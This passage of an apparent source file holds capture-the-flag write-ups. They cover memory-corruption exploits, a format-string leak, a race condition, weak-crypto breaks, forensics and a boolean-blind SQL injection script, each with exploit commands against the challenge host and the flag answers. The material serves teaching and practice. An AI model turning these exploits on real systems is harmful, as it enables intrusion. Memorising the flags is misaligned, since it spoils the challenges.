compared against `0x44434241` (little-endian for 'A' 'B' 'C' 'D').

## Exploitation

```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*16 + b'ABCD')" | nc chals.tropicalhunters.com 9002
```

## Flag

```
TH{FDSm1af2921WSINb1a3EwFQE}
```
"""

WRITEUPS[5] = r"""
## Analysis

The program derives two keys from `getpid()` (`key1 = pid ^ 0x13579bdf`,
`key2 = key1 ^ 0x2468ace0`) and calls `printf(user_message, key1, key2)`. Since the
"message" is fully controlled by the user, sending the format string `%x %x` itself
makes `printf` consume those two values from registers (`rsi`, `rdx`) and print them in
hexadecimal. The program then asks for those same keys via `scanf("%x %x", ...)` to
validate them.

## Exploitation

See `solve.py`:

1. Send `"%x %x\n"` as the message, receiving `key1 key2` in hex.
2. Send those same two hex values back as the answer to `scanf`; the program validates
   them and prints the flag.

```bash
python3 solve.py chals.tropicalhunters.com 9004
```

## Flag

```
TH{VlLhSX4IY89DXTZoBZAk3gml}
```
"""

WRITEUPS[6] = r"""
## Analysis

The debt is fixed at `0xfffffff0` (4294967280) as an unsigned 32-bit integer. The
payment (0 to 100) is added to that debt in 32 bits, and success requires the
resulting total to be `<= 9`. Since `0xfffffff0 + 16 = 0x100000000`, which overflows to
0 in 32 bits, paying 16 (or any value between 16 and 25) settles the debt through
overflow.

## Exploitation

```bash
printf '16\n' | nc chals.tropicalhunters.com 9007
```

## Flag

```
TH{4WlMGgczl5uyXw0HXje5IGQv}
```
"""

WRITEUPS[7] = r"""
## Analysis

The 4-integer array (`rbp-0x1c`) sits right after the "permission" variable
(`rbp-0x20`), 4 bytes earlier. The code validates `index <= 3` but never validates the
lower bound, so `index = -1` points directly at the permission variable, which is
compared against `0x539` (1337).

## Exploitation

```bash
printf -- '-1 1337\n' | nc chals.tropicalhunters.com 9005
```

## Flag

```
TH{FCvLQLjjRhkTlGUeehqRp8bm}
```
"""

WRITEUPS[8] = r"""
## Analysis

The program opens a `tmpfile()` holding the flag, calls `dup2(fileno(tmp), 7)` to
duplicate that descriptor onto fd 7, then checks whether `fileno(tmp) == 7`. Since the
tmpfile's original fd was never 7, that check fails, and the program calls
`fclose(tmp)` on the original fd. That does not close fd 7, which remains a valid
reference to the same open file. The program then lets the user freely choose which
descriptor to read (3 to 9).

## Exploitation

```bash
printf '7\n' | nc chals.tropicalhunters.com 9011
```

## Flag

```
TH{5KZMjn51mOCC2bjnTxCVJpfq}
```
"""

WRITEUPS[9] = r"""
## Analysis

The program allocates RWX memory with `mmap`, reads up to 16 bytes from the user into
it, executes it as a function (`call rax`), and checks that `eax == 0x1337`. There is no
protection at all; raw machine code sent by the user runs directly.

## Exploitation

`mov eax, 0x1337; ret` is only 6 bytes (`b8 37 13 00 00 c3`):

```bash
printf '\xb8\x37\x13\x00\x00\xc3' | nc chals.tropicalhunters.com 9008
```

## Flag

```
TH{yqKOECqoaUb0RvrUUl83xdlx}
```
"""

WRITEUPS[4] = r"""
## Analysis

`next_slot` starts at 1, so the only index `release_slot()` accepts as input is 0.
`release_slot()` never checks whether a slot is already in the free list, only whether
the index is valid and whether the list is not full (max 2). Freeing slot 0 twice
(`0 0`) leaves the free list as `[0, 0]`. The next two calls to `allocate_slot()` pop
that list in LIFO order and both return index 0, meaning both "badges" get the same
pointer (`&slots[0]`), so `ptr1 == ptr2`.

The program sets `*ptr2 = 0`, asks for a new value, writes it to `*ptr1` (the same
address), and then compares `*ptr2 == 1337`. Since both point at the same byte, writing
`1337` directly satisfies the check.

## Exploitation

```bash
printf '0 0\n1337\n' | nc chals.tropicalhunters.com 9009
```

## Flag

```
TH{hOFCRDxLA7lQWmtlgevzLsu2}
```
"""

WRITEUPS[13] = r"""
## Analysis

A `0x28`-byte object holds a function pointer at offset `+0x20` (pointing to
`normal_delivery`). It is freed with `free()`, and a second object of the same size is
then allocated, which glibc's tcache allocator reuses at the exact same address as the
freed chunk. The program reads up to `0x28` user-controlled bytes into that second
object, then calls the function pointer that still lives at `+0x20` of the first
pointer (pointing to the same memory).

## Exploitation

`0x20` bytes of padding followed by the address of `win()` (`0x401291`, which prints
the flag and exits) in little-endian:

```bash
python3 -c "import struct,sys; sys.stdout.buffer.write(b'A'*0x20 + struct.pack('<Q', 0x401291))" | nc chals.tropicalhunters.com 9003
```

## Flag

```
TH{6ecqllFn2b105wWhVh5jmxq2}
```
"""

WRITEUPS[12] = r"""
## Analysis

`cmd_read` runs `lstat()` on the file (checking that it is a regular file, not a
symlink) and `fopen()`s it to confirm its content is `PUBLIC`. It then prints a message,
calls `sleep(3)`, and reopens the same path without revalidating anything, this time
comparing it against `SECRET` to hand out the flag. Since the service allows several
connections to share the same session, the file can be replaced by another connection
during those three seconds. In addition, `cmd_link` calls `symlink()` on a temporary
file and then `rename()`s it onto the destination name, which atomically replaces any
existing file, regular or not, with the symlink.

## Exploitation

Two connections sharing the same session, see `race.py`:

1. Connection A: `write foo PUBLIC`, `write secret SECRET`.
2. Connection B: joins with the same session.
3. Connection A: `read foo`, passes the first check, and enters the 3-second sleep.
4. During those 3 seconds, Connection B: `link foo secret`, atomically replacing `foo`
   with a symlink to `secret`.
5. Connection A wakes up, reopens `foo` (now a symlink to `secret`), reads `SECRET`, and
   receives the flag.

```bash
python3 race.py chals.tropicalhunters.com 9010 mi_sesion_unica
```

## Flag

```
TH{RLnl6YM4uxOq7SPjS7nTuebU}
```
"""

WRITEUPS[21] = r"""
## Analysis

The provided note is a single string with no key anywhere in the challenge, only the
hint that it is built from layers. Inspecting the string shows it is composed
exclusively of hexadecimal digits, which decodes to a second string built exclusively
from the Base64 alphabet. Decoding that layer in turn produces a string using only
uppercase letters, digits 2 through 7, and padding `=`, the alphabet of Base32.

## Exploitation

Peel the layers in order: hex decode, then Base64 decode, then Base32 decode.

```python
import base64
s = open("note.txt").read().strip()
d1 = bytes.fromhex(s)
d2 = base64.b64decode(d1)
flag = base64.b32decode(d2)
print(flag)
```

Each step was identified by checking which charset the intermediate string belonged to
(hex digits only, then the Base64 alphabet only) before applying the next decode.

## Flag

```
TH{thr33_l4y3rs_z3r0_k3ys}
```
"""

WRITEUPS[42] = r"""
## Analysis

A long ciphertext is encrypted with a Vigenere cipher: a short keyword repeating over
the whole message, shifting each letter by the corresponding keyword letter. The key
length is unknown, but Vigenere ciphertext leaks it through repeated letter frequency
once split by residue class modulo the key length.

## Exploitation

For each candidate key length L, split the ciphertext into L interleaved streams (all
characters at position `i mod L == j`). Each stream is a plain Caesar shift of the
underlying plaintext, so its letter frequencies should resemble Spanish/English
letter frequencies for the correct shift. Score every shift of every stream with a
chi-squared statistic against expected letter frequencies, and pick the shift that
minimizes it; sum the best scores across all L streams to score the candidate key
length itself.

```python
from collections import Counter

EXPECTED = {...}  # standard English letter frequencies

def chi2_score(text):
    best = (None, float("inf"))
    n = len(text)
    for shift in range(26):
        shifted = [(ord(c) - ord('A') - shift) % 26 for c in text]
        counts = Counter(shifted)
        score = sum((counts.get(i, 0) - EXPECTED[i] * n) ** 2 / (EXPECTED[i] * n or 1)
                     for i in range(26))
        if score < best[1]:
            best = (shift, score)
    return best

for L in range(1, 20):
    total = 0
    key = []
    for j in range(L):
        stream = ciphertext[j::L]
        shift, score = chi2_score(stream)
        key.append(shift)
        total += score
    # L = 6 minimizes total, with key bytes spelling XNJSFE
```

Key length 6 gives the lowest aggregate score, and the recovered per-position shifts
spell the keyword `XNJSFE`. Decrypting the full ciphertext with that repeating key
yields readable text ending in the flag.

## Flag

```
TH{p0ly_m34ns_m4ny_4lph4b3ts}
```
"""

WRITEUPS[45] = r"""
## Analysis

A short note is encrypted with a classic Caesar cipher: every letter shifted by a
fixed amount. Since the alphabet only allows 25 non-trivial shifts, the keyspace is
small enough to try all of them and read off the one that produces readable text.

## Exploitation

```python
ct = open("note.txt").read().strip()
for shift in range(26):
    pt = "".join(
        chr((ord(c) - ord('A') - shift) % 26 + ord('A')) if c.isalpha() else c
        for c in ct
    )
    if "TH{" in pt:
        print(shift, pt)
```

Shift 17 produces the readable plaintext containing the flag.

## Flag

```
TH{25_sp1ns_4nd_y0u_w1n}
```
"""

WRITEUPS[23] = r"""
## Analysis

The ciphertext is XOR-encrypted with a single repeating byte, the simplest possible
key. With only 256 possible keys, every one can be tried directly and scored by
whether the result is readable and matches the expected flag format.

## Exploitation

```python
ct = bytes.fromhex(open("message.txt").read().strip())
for key in range(256):
    pt = bytes(b ^ key for b in ct)
    if pt.startswith(b"TH{") and pt.endswith(b"}"):
        print(key, pt)
```

Key `145` produces the flag.

## Flag

```
TH{256_tr13s_1s_n0th1ng}
```
"""

WRITEUPS[24] = r"""
## Analysis

The ciphertext is XOR-encrypted with a repeating key longer than a single byte. The
key length is not given, but the plaintext is known to be a flag: it starts with
`TH{` and ends with `}`. Those four known plaintext bytes constrain the key bytes at
their respective positions modulo the (unknown) key length, for any key length for
which the positions 0, 1, 2, and the last index do not collide inconsistently.

## Exploitation

For each candidate key length `L` from 1 upward, derive the key bytes at the residues
fixed by the known plaintext (`0`, `1`, `2`, and `len(ct)-1`, each taken mod `L`). For
the remaining residues, intersect, across every ciphertext byte sharing that residue,
the set of key bytes that would decrypt it to a printable ASCII character. If that
intersection stays small enough, brute-force the remaining combinations and keep the
one that decrypts the whole ciphertext to printable text starting with `TH{` and
ending with `}`.

```python
import itertools

ct = bytes.fromhex(open("ciphertext.txt").read().strip())
n = len(ct)
known = {0: ord('T'), 1: ord('H'), 2: ord('{'), n - 1: ord('}')}
printable = set(range(0x20, 0x7f))

for L in range(1, n):
    key_known = {}
    ok = True
    for pos, pc in known.items():
        j = pos % L
        kb = ct[pos] ^ pc
        if j in key_known and key_known[j] != kb:
            ok = False
            break
        key_known[j] = kb
    if not ok:
        continue
    unknown = [j for j in range(L) if j not in key_known]
    cand = {}
    for j in unknown:
        positions = [p for p in range(n) if p % L == j]
        s = None
        for p in positions:
            poss = {ct[p] ^ ch for ch in printable}
            s = poss if s is None else s & poss
        cand[j] = s
    total = 1
    for s in cand.values():
        total *= len(s)
    if total > 2_000_000:
        continue
    for combo in itertools.product(*cand.values()):
        key = [0] * L
        for j, kb in key_known.items():
            key[j] = kb
        for j, kb in zip(unknown, combo):
            key[j] = kb
        out = bytes(ct[i] ^ key[i % L] for i in range(n))
        if all(32 <= b < 127 for b in out) and out[:3] == b"TH{" and out[-1:] == b"}":
            print(L, bytes(key), out)
```

Key length 4 (`qfil`) is the only one producing a fully printable match.

## Flag

```
TH{th3_l4st_byt3_c0unts_t00}
```
"""

WRITEUPS[22] = r"""
## Analysis

A secret integer was transformed with `c = (a * secret + b) mod p` for a public prime
`p` and public `a`, `b`, `c`. This is a linear congruence: inverting it only requires
the modular inverse of `a` modulo `p`, which exists because `p` is prime and `a` is
not a multiple of it.

## Exploitation

```python
secret = ((c - b) * pow(a, -1, p)) % p
flag = secret.to_bytes((secret.bit_length() + 7) // 8, "big")
print(flag)
```

## Flag

```
TH{d1v1d1ng_1s_mult1ply1ng_by_th3_1nv3rs3}
```
"""

WRITEUPS[25] = r"""
## Analysis

RSA with a 2048-bit modulus is unbreakable by factoring, but the public exponent is
`e = 3` and the message is short relative to the modulus. If the plaintext integer
`m` satisfies `m^3 < n` (no modular wraparound happened during encryption), then
`c = m^3` exactly over the integers, and `m` can be recovered with a plain integer
cube root, no RSA private key needed.

## Exploitation

```python
def icbrt(x):
    lo, hi = 0, 1 << ((x.bit_length() // 3) + 2)
    while lo < hi:
        mid = (lo + hi + 1) // 2
        lo = mid if mid ** 3 <= x else lo
        hi = hi if mid ** 3 <= x else mid - 1
    return lo

m = icbrt(c)
assert m ** 3 == c
print(m.to_bytes((m.bit_length() + 7) // 8, "big"))
```

The cube root is exact on the first try, confirming no padding and no wraparound.

## Flag

```
TH{sm4ll_3_4nd_n0_p4dd1ng}
```
"""

WRITEUPS[41] = r"""
## Analysis

The vault uses AES-256-CBC with the key derived as `sha256(password)`. The challenge
states the password is one "everyone knows" and "nobody would guess" as a strong
password, which points directly at the most common leaked password of all,
`iloveyou`, rather than at brute-forcing the key space.

## Exploitation

```python
import base64, hashlib
from Crypto.Cipher import AES

iv = base64.b64decode("3YvfDb5Z0jaFjYCDSfjgnw==")
ct = base64.b64decode("3LiGvUVdR2A5FTwSj2qLBmyVxfI5Rug9k9RG1Zs2cvw=")

for pw in ["123456", "password", "iloveyou", "qwerty", ...]:
    key = hashlib.sha256(pw.encode()).digest()
    pt = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
    pad = pt[-1]
    if 1 <= pad <= 16 and pt[-pad:] == bytes([pad]) * pad:
        print(pw, pt[:-pad])
```

The password `iloveyou` produces a block with valid PKCS#7 padding and reveals the
flag.

## Flag

```
TH{r0cky0u_knows_y0ur_s3cr3ts}
```
"""

WRITEUPS[43] = r"""
## Analysis

RSA normally uses two distinct primes `p` and `q` with `n = p * q`. Here the key
generator reused the same prime for both, so `n = p^2` is a perfect square. Recovering
`p` is then a plain integer square root, after which the private key follows exactly
as in standard RSA with `p` and `q` both equal to that root.

## Exploitation

```python
import math

p = math.isqrt(n)
assert p * p == n
phi = p * (p - 1)
d = pow(e, -1, phi)
m = pow(c, d, n)
print(m.to_bytes((m.bit_length() + 7) // 8, "big"))
```

## Flag

```
TH{sqr00t_g1v3s_y0u_p}
```
"""

WRITEUPS[44] = r"""
## Analysis

RSA with a modulus of only 128 bits is far too small for its factors to resist
Pollard's rho algorithm, which finds a non-trivial factor in a fraction of a second
for moduli this size.

## Exploitation

```python
import math, random

def pollard_rho(n):
    x = y = random.randint(2, n - 1)
    c = random.randint(1, n - 1)
    d = 1
    while d == 1:
        x = (x * x + c) % n
        y = (y * y + c) % n
        y = (y * y + c) % n
        d = math.gcd(abs(x - y), n)
    return d

p = pollard_rho(n)
q = n // p
phi = (p - 1) * (q - 1)
d = pow(e, -1, phi)
m = pow(c, d, n)
print(m.to_bytes((m.bit_length() + 7) // 8, "big"))
```

## Flag

```
TH{f4ct0rdb}
```
"""

WRITEUPS[63] = r"""
## Analysis

The recipe card between the `INICIO DE LA FICHA` / `FIN DE LA FICHA` markers is
encrypted; the surrounding letter is plain text. The letter describes "a typewriter
with two wheels: one multiplies the letters, and the other shifts them", configured
following a rule from the grandmother: "always five cups of flour for every eight of
sugar." That description is an affine cipher, `c = (a * p + b) mod 26`, applied only
to letters (accentless, uppercase and lowercase handled the same way, digits and
punctuation left untouched), with `a = 5` (multiplies) and `b = 8` (shifts).

## Exploitation

Decrypting an affine cipher only needs the modular inverse of `a` modulo 26:

```python
a, b = 5, 8
a_inv = pow(a, -1, 26)

def decrypt_char(ch):
    if ch.isupper():
        return chr((a_inv * (ord(ch) - 65 - b)) % 26 + 65)
    if ch.islower():
        return chr((a_inv * (ord(ch) - 97 - b)) % 26 + 97)
    return ch

ficha = extract_between(text, "INICIO DE LA FICHA", "FIN DE LA FICHA")
print("".join(decrypt_char(c) for c in ficha))
```

Decrypting only the fenced section recovers the full gingerbread recipe in readable
Spanish, along with a margin note signed "Los Traviesos" that contains the flag
directly.

## Flag

```
TH{la_receta_afin_de_mama_claus_92}
```
"""

WRITEUPS[26] = r"""
## Analysis

Checking the file's magic bytes instead of trusting its `.doc` extension shows it
starts with the PNG signature (`89 50 4E 47 0D 0A 1A 0A`), not the OLE/Compound File
signature Word expects. Word's "damaged document" error is simply a mismatch between
the real file type and the name given to it.

## Exploitation

```bash
file informe_final.doc
# informe_final.doc: PNG image data, 800 x 500, 8-bit/color RGB, non-interlaced
cp informe_final.doc informe_final.png
```

Opening the renamed file as an image shows a PixelWorks internal memo with the
credential transcribed in plain text.

## Flag

```
TH{la_extension_no_define_al_archivo_45}
```
"""

WRITEUPS[27] = r"""
## Analysis

The capture contains unencrypted HTTP traffic between a workstation and the internal
NovaTech Labs portal. Following the TCP stream for the request to
`/intranet/avisos/simulacro.html` shows the full response body in clear text,
including a Base64-encoded verification code meant only for the monitoring team.

## Exploitation

```bash
tcpdump -r captura_incidente.pcap -A | grep -A5 "simulacro.html"
```

The HTTP response body contains the line:

```
<strong>VEh7aHR0cF92aWFqYV9lbl90ZXh0b19wbGFub184MH0=</strong>
```

```python
import base64
print(base64.b64decode("VEh7aHR0cF92aWFqYV9lbl90ZXh0b19wbGFub184MH0=").decode())
```

## Flag

```
TH{http_viaja_en_texto_plano_80}
```
"""

WRITEUPS[28] = r"""
## Analysis

The PowerShell script reads normally without execution. A single variable,
`$notaCodificada`, holds a Base64 string that the script itself decodes and prints at
runtime; reading the script source directly gives the same string without needing to
run anything.

## Exploitation

```python
import base64
print(base64.b64decode(
    "UmVjb3JkYXRvcmlvIGRlbCB0ZWNuaWNvOiBsYSBjbGF2ZSBkZWwgaW5jaWRlbnRlIGVzIFRIe3Bvd2Vy"
    "c2hlbGxfY29kaWZpY2Fkb19ub19jaWZyYWRvXzExfQ=="
).decode())
```

## Flag

```
TH{powershell_codificado_no_cifrado_11}
```
"""

WRITEUPS[29] = r"""
## Analysis

The zip extracts without a password into five plain files. Nothing in the written
notes directly states the flag, but the support email thread explains that the
access code was stored Base64-encoded in `config/app_config.ini` under
`codigo_acceso`, since the application's configuration format required it, not as a
secret.

## Exploitation

```bash
unzip evidencia_estacion_07.zip
```

```python
import base64
value = "Q8OzZGlnbyBkZSBhY2Nlc28gZGUgbGEgZXN0YWNpw7NuIDA3OiBUSHtkb3NfcGlzdGFzX3VuYV9yZXNwdWVzdGFfMjAyNn0uIE5vIGxvIGNvbXBhcnRhcyBjb24gbmFkaWUu"
print(base64.b64decode(value).decode())
```

## Flag

```
TH{dos_pistas_una_respuesta_2026}
```
"""

WRITEUPS[30] = r"""
## Analysis

The note is a short cover text followed by a block of space-separated hexadecimal
byte pairs. Decoding that block directly yields the hidden sentence written in the
margin.

## Exploitation

```python
lines = open("nota_hex.txt").read().splitlines()[4:]
hexstr = "".join("".join(l.split()) for l in lines)
print(bytes.fromhex(hexstr).decode())
```

## Flag

```
TH{hex_es_solo_otra_forma_de_escribir_16}
```
"""

WRITEUPS[31] = r"""
## Analysis

The script reconstructs its "internal note" at runtime by concatenating several
variables (`$registro`, `$sello`, `$marca`, `$codigo`, `$etiqueta`) in a specific
order before Base64-decoding the result. Reading the source without running it is
enough, as long as the concatenation order (`-join` order given in the script) is
respected.

## Exploitation

```python
import base64
parts = (
    "Tm90YSBpbnRlcm5hIGRlIEF"
    "1cm9yYTogbGEgY2xhd"
    "mUgZGVsIHJlcG9ydGUgZXMgVE"
    "h7dmFyaWFibGVzX3VuaWRh"
    "c19yZXZlbGFuX2xhX3ZlcmRhZF85OX0="
)
print(base64.b64decode(parts).decode())
```

## Flag

```
TH{variables_unidas_revelan_la_verdad_99}
```
"""

WRITEUPS[32] = r"""
## Analysis

Out of 108 lines in the combined auth/http/system log, only one uses the `[ALERT]`
level, instead of the usual `[INFO]` or `[WARN]`: an admin login from an external
`10.0.99.66` address at 03:00, right after four failed attempts, explicitly annotated
as `acceso_fuera_de_horario_desde_ip_desconocida` and carrying a Base64 `mensaje`
field.

## Exploitation

```bash
grep -oE '\[[A-Z]+\]' servidor_nocturno.log | sort -u
grep ALERT servidor_nocturno.log
```

```python
import base64
print(base64.b64decode("VEh7ZWxfbG9nX251bmNhX21pZW50ZV8wMzAwfQ==").decode())
```

## Flag

```
TH{el_log_nunca_miente_0300}
```
"""

WRITEUPS[60] = r"""
## Analysis

An SMS warns that a year-end bonus is "on hold" unless confirmed through a shortened
link, `ch.lat/Ag24`. The shortener's full log records every code and its destination,
including other shortened links, so the redirect chain can be followed entirely
offline instead of visiting the live (and possibly malicious) link.

## Exploitation

```python
import csv

rows = {}
with open("chat_export.csv") as f:
    for row in csv.DictReader(f):
        rows[row["codigo"]] = row["destino"]

code = "Ag24"
while code in rows:
    dest = rows[code]
    print(code, "->", dest)
    if dest.startswith("https://ch.lat/"):
        code = dest.split("/")[-1]
    else:
        break
```

The chain resolves through two more short links to a final URL on
`taIlerdesanta.lat` (a homograph of the real domain, with a capital `I` in place of an
`l`), whose query string is itself percent-encoded and contains the flag directly:

```python
import urllib.parse
print(urllib.parse.unquote(final_query))
```

## Flag

```
TH{los_enlaces_cortos_tambien_mienten_30}
```
"""

WRITEUPS[61] = r"""
## Analysis

The email claims to be from Santa but was sent from `taIlerdesanta.lat`, a homograph
of the real `tallerdesanta.lat` domain using a capital `I` in place of a lowercase
`l`, a classic phishing technique. The attached HTML page, meant to harvest the
recipient's current and new password, carries the flag in an HTML comment left by
its authors.

## Exploitation

```bash
grep -i "From:" correo_santa.eml
# From: "Santa Claus" <santa@taIlerdesanta.lat>
```

```python
import base64, email
msg = email.message_from_file(open("correo_santa.eml"))
for part in msg.walk():
    if part.get_filename() == "Reinicio_Clave.html":
        print(base64.b64decode(part.get_payload()).decode())
```

The decoded attachment contains:

```html
<!--
  nota interna (no borrar):
  lote de diciembre listo, mandar las claves al jefe.
  kit: TH{santa_no_escribe_con_i_mayuscula_46}
  ...
-->
```

## Flag

```
TH{santa_no_escribe_con_i_mayuscula_46}
```
"""

WRITEUPS[65] = r"""
## Analysis

Among 3000 Windows Security events (logons, logoffs, process creation, failed
logons, and privilege assignments), only four `4672` (special privileges assigned)
events exist. One of them assigns full administrative privileges to an account named
`elfo.temporal` whose SID (`S-1-5-21-2412-1225-2026-1113`) is identical to the SID
already seen for `tecnico.redes`, meaning the same underlying account was renamed or
reused under a throwaway name. That logon came in over RDP (`LogonType 10`) from
workstation `TALLER-TEMP-01` / `10.12.24.37`.

## Exploitation

```python
import json
data = [json.loads(l) for l in open("dc_eventos.jsonl")]
for d in data:
    if d["EventID"] == 4672:
        print(d["TimeCreated"], d["EventData"]["SubjectUserName"], d["EventData"]["SubjectUserSid"])
```

Following that logon's `LogonId` through subsequent `4688` (process creation) events
shows reconnaissance (`whoami /groups`, `net group "Domain Admins" /domain`), a
listing of `C:\Taller\Lista`, and finally a hidden, Base64-encoded PowerShell command
(`-EncodedCommand`) that copies `mapa_de_ruta_nochebuena.kml` to
`\\10.12.24.37\botin$` before deleting `buenos_y_traviesos.csv` and its backup.

```python
import base64
cmd = "<EncodedCommand value>"
print(base64.b64decode(cmd).decode("utf-16-le"))
```

The decoded script ends with a comment containing the flag.

## Flag

```
TH{el_elfo_temporal_borro_la_lista_41}
```
"""

WRITEUPS[66] = r"""
## Analysis

`fdisk` and `file` identify the image as a raw FAT16 volume (no partition table).
Mounting/listing it with `mdir` shows only three visible entries, but the root
directory region of a FAT volume keeps deleted entries around (marked with the
`0xE5` tombstone byte in the first filename byte) until the space is reused, and
deletion only clears the file's FAT cluster chain, not its actual cluster data.

## Exploitation

```python
import struct
data = open("usb_establo.img", "rb").read()
bps, spc, reserved, nfats, root_entries, spf = 512, 4, 4, 2, 512, 32
root_start = (reserved + nfats * spf) * bps
data_start = root_start + root_entries * 32
root = data[root_start:root_start + root_entries * 32]

def cluster_offset(n):
    return data_start + (n - 2) * spc * bps

for i in range(0, len(root), 32):
    e = root[i:i + 32]
    if e[0] == 0xE5:
        size = struct.unpack("<I", e[28:32])[0]
        cluster = struct.unpack("<H", e[26:28])[0]
        nclusters = (size + spc * bps - 1) // (spc * bps)
        buf = b"".join(
            data[cluster_offset(cluster + j):cluster_offset(cluster + j) + spc * bps]
            for j in range(nclusters)
        )[:size]
        open(f"recovered_{cluster}.bin", "wb").write(buf)
```

Even though the FAT table entries for those clusters were already zeroed (marking
them free), the underlying cluster bytes were never overwritten. One of the two
deleted files recovers intact as a PNG image containing the flag.

## Flag

```
TH{la_usb_recuerda_lo_borrado_67}
```
"""

WRITEUPS[33] = r"""
## Analysis

The JPEG's End Of Image marker (`FF D9`) does not fall at the end of the file: 750
extra bytes follow it. Those bytes are themselves a valid ZIP local file header
(`PK\x03\x04`), meaning a ZIP archive was concatenated directly onto the JPEG,
a technique that keeps the file opening normally as an image while still carrying a
second payload parseable by any ZIP tool that scans from the end of the file.

## Exploitation

```python
data = open("boceto_final.jpg", "rb").read()
idx = data.rfind(b"\xff\xd9")
open("attached.zip", "wb").write(data[idx + 2:])
```

```bash
unzip attached.zip
cat paquete/mensaje_de_la_disenadora.txt
```

## Flag

```
TH{un_zip_escondido_tras_la_foto_22}
```
"""

WRITEUPS[34] = r"""
## Analysis

The artwork's color channels look unremarkable individually, but isolating the least
significant bit of the blue channel across every pixel and rendering it as a
black-and-white image (bit set = white, bit clear = black) reveals legible text
drawn directly into that bit plane, no byte-alignment or decoding needed.

## Exploitation

```python
from PIL import Image

im = Image.open("obra_prisma.png").convert("RGB")
w, h = im.size
px = im.load()
out = Image.new("L", (w, h))
opx = out.load()
for y in range(h):
    for x in range(w):
        opx[x, y] = 255 if (px[x, y][2] & 1) else 0
out.save("lsb_blue.png")
```

## Flag

```
TH{el_canal_azul_guarda_secretos}
```
"""

WRITEUPS[35] = r"""
## Analysis

The "static and chirps" in the recording are not noise: plotting the signal's
spectrogram (frequency content over time) reveals text drawn directly into the audio
spectrum, a common technique for hiding messages that are invisible in the waveform
but immediately visible once the frequency domain is rendered.

## Exploitation

```python
import wave, numpy as np
import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt

w = wave.open("ultima_transmision.wav", "rb")
fr = w.getframerate()
sig = np.frombuffer(w.readframes(w.getnframes()), dtype=np.int16).astype(float)
plt.specgram(sig, Fs=fr, NFFT=1024, noverlap=512, cmap="inferno")
plt.savefig("spectrogram.png", dpi=150)
```

The rendered spectrogram spells out the flag directly.

## Flag

```
TH{ondas_visibles_88}
```
"""

WRITEUPS[36] = r"""
## Analysis

As with id33, the JPEG has 170 extra bytes trailing its End Of Image marker. Here the
appended data is not a second archive but a plain-text internal note left directly in
the file, containing a Base64-encoded access code.

## Exploitation

```python
data = open("banner_portal.jpg", "rb").read()
idx = data.rfind(b"\xff\xd9")
print(data[idx + 2:])
```

```python
import base64
print(base64.b64decode("VEh7Y2FkZW5hc192aXNpYmxlc19lbnRyZV9ieXRlc18wN30=").decode())
```

## Flag

```
TH{cadenas_visibles_entre_bytes_07}
```
"""

WRITEUPS[37] = r"""
## Analysis

As with id33, a ZIP archive is concatenated after the JPEG's End Of Image marker, but
this one is password protected. The photo's own EXIF metadata (`UserComment`) states
the password in plain text: "Clave del archivo adjunto: aurora-glaciar-2026" , the
photo itself was "announcing" where the key was, per the challenge's hint.

## Exploitation

```python
import exifread
with open("expedicion.jpg", "rb") as f:
    tags = exifread.process_file(f, details=True)
print(tags["EXIF UserComment"])
# Clave del archivo adjunto: aurora-glaciar-2026
```

```bash
data = open("expedicion.jpg","rb").read()
idx = data.rfind(b"\xff\xd9")
open("attached.zip","wb").write(data[idx+2:])
7z x -paurora-glaciar-2026 attached.zip
```

## Flag

```
TH{la_clave_estaba_en_los_metadatos_33}
```
"""

WRITEUPS[38] = r"""
## Analysis

No special tool is required beyond an EXIF reader: the photo's `UserComment` field
holds a Base64 string directly.

## Exploitation

```python
import exifread
with open("ultima_foto.jpg", "rb") as f:
    tags = exifread.process_file(f)
print(tags["EXIF UserComment"])
```

```python
import base64
print(base64.b64decode("VEh7bG9zX21ldGFkYXRvc19jdWVudGFuX2hpc3Rvcmlhc18wMX0=").decode())
```

## Flag

```
TH{los_metadatos_cuentan_historias_01}
```
"""

WRITEUPS[39] = r"""
## Analysis

The flag sits directly in the `ImageDescription` EXIF field, Base64-encoded.

## Exploitation

```python
import exifread
with open("reportaje.jpg", "rb") as f:
    tags = exifread.process_file(f)
print(tags["Image ImageDescription"])
```

```python
import base64
print(base64.b64decode(
    "Tm90YSBkZWwgcGVyaW9kaXN0YTogc2kgZW5jdWVudHJhcyBlc3RvLCBsYSBjbGF2ZSBkZWwgcmVwb3J0"
    "YWplIGVzIFRIe2Jhc2U2NF9ub19lc19jaWZyYWRvXzY0fQ=="
).decode())
```

## Flag

```
TH{base64_no_es_cifrado_64}
```
"""

WRITEUPS[2] = r"""
## Analysis

The product search endpoint, `/api/productos/buscar?q=`, wraps the input in a single
`LIKE '%{q}%'` clause inside a hand-built SQL query against SQLite, with no
parameterization. SQL comments (`--`, `/* */`) do not terminate the statement in this
setup (every comment-based payload returns HTTP 500), and `UNION SELECT` also fails
regardless of column count or type matching, which means the parameter is concatenated
only once rather than reused across two clauses. A plain `q="'"` returns 500 (broken
syntax) while closing and reopening the quote correctly returns 200, confirming the
injection point without needing comments or UNION at all: a boolean-blind technique
works instead.

## Exploitation

The payload `q = "zzz' OR (<condition>) OR 'www"` returns the full 19-row catalog when
`<condition>` is true and 0 rows when false. Using this oracle, first confirm a hidden
table exists (`(SELECT count(*) FROM sqlite_master WHERE name='cuaderno_de_fiados')=1`),
then extract its full `CREATE TABLE` statement character by character via binary search
on `unicode(substr((SELECT sql FROM sqlite_master WHERE name='cuaderno_de_fiados'), i, 1))`:

```python
import requests

URL = "http://chals.tropicalhunters.com:9014/api/productos/buscar"

def oracle(cond):
    q = f"zzz' OR ({cond}) OR 'www"
    r = requests.get(URL, params={"q": q})
    return len(r.json()) > 0

def binary_search_char(expr):
    lo, hi = 0, 255
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"({expr})>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo

sql_expr = "(SELECT sql FROM sqlite_master WHERE name='cuaderno_de_fiados')"
length = binary_search_char(f"length({sql_expr})")
result = ""
for i in range(1, length + 1):
    code = binary_search_char(f"unicode(substr({sql_expr},{i},1))")
    result += chr(code)
print(result)
```

The recovered `CREATE TABLE` statement embeds the flag directly inside a `CHECK`
constraint, not in any row of data:

```sql
CREATE TABLE cuaderno_de_fiados (
    id INTEGER PRIMARY KEY,
    vecino TEXT NOT NULL,
    debe INTEGER NOT NULL,
    nota TEXT CHECK (nota IS NULL OR nota <> 'TH{fiado_hasta_el_viernes_12}')
)
```

## Flag

```
TH{fiado_hasta_el_viernes_12}
```
"""

